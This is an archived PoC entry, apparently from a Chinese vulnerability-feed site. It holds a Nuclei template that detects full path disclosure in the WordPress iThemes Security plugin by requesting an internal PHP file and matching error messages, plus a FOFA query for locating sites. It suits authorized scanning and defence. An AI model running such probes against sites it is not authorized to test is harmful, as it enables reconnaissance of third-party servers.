---
title: 'wp-better-wp-security-fpd: WordPress Plugin iThemes Security - Full Path Disclosure'
cve: ''
severity: 低危
type: ''
vendor: wordpress
product: WordPress Plugin iThemes Security
published: '2026-01-08'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/wordpress/wp-better-wp-security-fpd.yaml
biupoc_url: https://poc.biu.life/ti/_HBlwtCZR_GEkzUZjoZGDQeR2iCW6NU0DcqcjmHdepLE6TilnWWUlpjhqmjCbh0BWdTqojSFMd8XF7ivXj9HAW9dZZMWXYAFhOJ-4-gzqlgrL9XjyaNNdgFOfdz98yZNl-cu
references:
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/misconfiguration/wordpress/wp-better-wp-security-fpd.yaml
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/wp-better-wp-security-fpd.yaml
- https://s4e.io/tools/wordpress-plugin-ithemes-security-full-path-disclosure-scanner
- https://www.acunetix.com/vulnerabilities/web/wordpress-plugin-ithemes-security-formerly-better-wp-security-information-disclosure-5-1-1/
- https://www.invicti.com/web-application-vulnerabilities/wordpress-plugin-ithemes-security-formerly-better-wp-security-information-disclosure-5-1-1
- https://wordpress.org/plugins/better-wp-security/
- https://wpscan.com/plugin/better-wp-security/
---

# wp-better-wp-security-fpd: WordPress Plugin iThemes Security - Full Path Disclosure

> 数据来源：[BiuPoC](https://poc.biu.life/ti/_HBlwtCZR_GEkzUZjoZGDQeR2iCW6NU0DcqcjmHdepLE6TilnWWUlpjhqmjCbh0BWdTqojSFMd8XF7ivXj9HAW9dZZMWXYAFhOJ-4-gzqlgrL9XjyaNNdgFOfdz98yZNl-cu) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：低危
- **影响产品**：WordPress Plugin iThemes Security
- **收录日期**：2026-01-08
- **PoC 状态**：Public

## 描述

WordPress Plugin iThemes Security files are publicly accessible without ABSPATH protection, exposing sensitive server path information through PHP error messages when accessed directly.

## PoC

```yaml
id: wp-better-wp-security-fpd

info:
  name: WordPress Plugin iThemes Security - Full Path Disclosure
  author: DhiyaneshDk
  severity: low
  description: |
    WordPress Plugin iThemes Security files are publicly accessible without ABSPATH protection, exposing sensitive server path information through PHP error messages when accessed directly.
  reference:
    - https://wordpress.org/plugins/better-wp-security/
  metadata:
    max-request: 1
    verified: true
    fofa-query: body="/plugins/better-wp-security/"
  tags: debug,wordpress,fpd,vuln,better-wp-security,wp-plugin

http:
  - method: GET
    path:
      - "{{BaseURL}}/wp-content/plugins/better-wp-security/core/admin-pages/page-logs.php"

    matchers:
      - type: dsl
        dsl:
          - 'status_code == 200 || status_code == 500'
          - 'contains(body, "better-wp-security")'
          - 'contains_any(body, "Fatal error", "Uncaught Error","Call to undefined") || contains_all(body, "Warning:","failed to open stream")'
        condition: and
# digest: 4a0a00473045022100c706b7d0037b9772a2d738540b7531824769fc0a60089df06c8812c207a6efcf02201830a8a8b96c486cbd87fe70a57072493078d8ff05952c605c5a4f49d7a7023f:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_wp-better-wp-security-fpd-wordpress-plugin-ithemes-security-full-path-disclosure.yaml`](../../pocs/2026/2026_wp-better-wp-security-fpd-wordpress-plugin-ithemes-security-full-path-disclosure.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/wordpress/wp-better-wp-security-fpd.yaml
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/misconfiguration/wordpress/wp-better-wp-security-fpd.yaml
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/wp-better-wp-security-fpd.yaml
- https://s4e.io/tools/wordpress-plugin-ithemes-security-full-path-disclosure-scanner
- https://www.acunetix.com/vulnerabilities/web/wordpress-plugin-ithemes-security-formerly-better-wp-security-information-disclosure-5-1-1/
- https://www.invicti.com/web-application-vulnerabilities/wordpress-plugin-ithemes-security-formerly-better-wp-security-information-disclosure-5-1-1
- https://wordpress.org/plugins/better-wp-security/
- https://wpscan.com/plugin/better-wp-security/
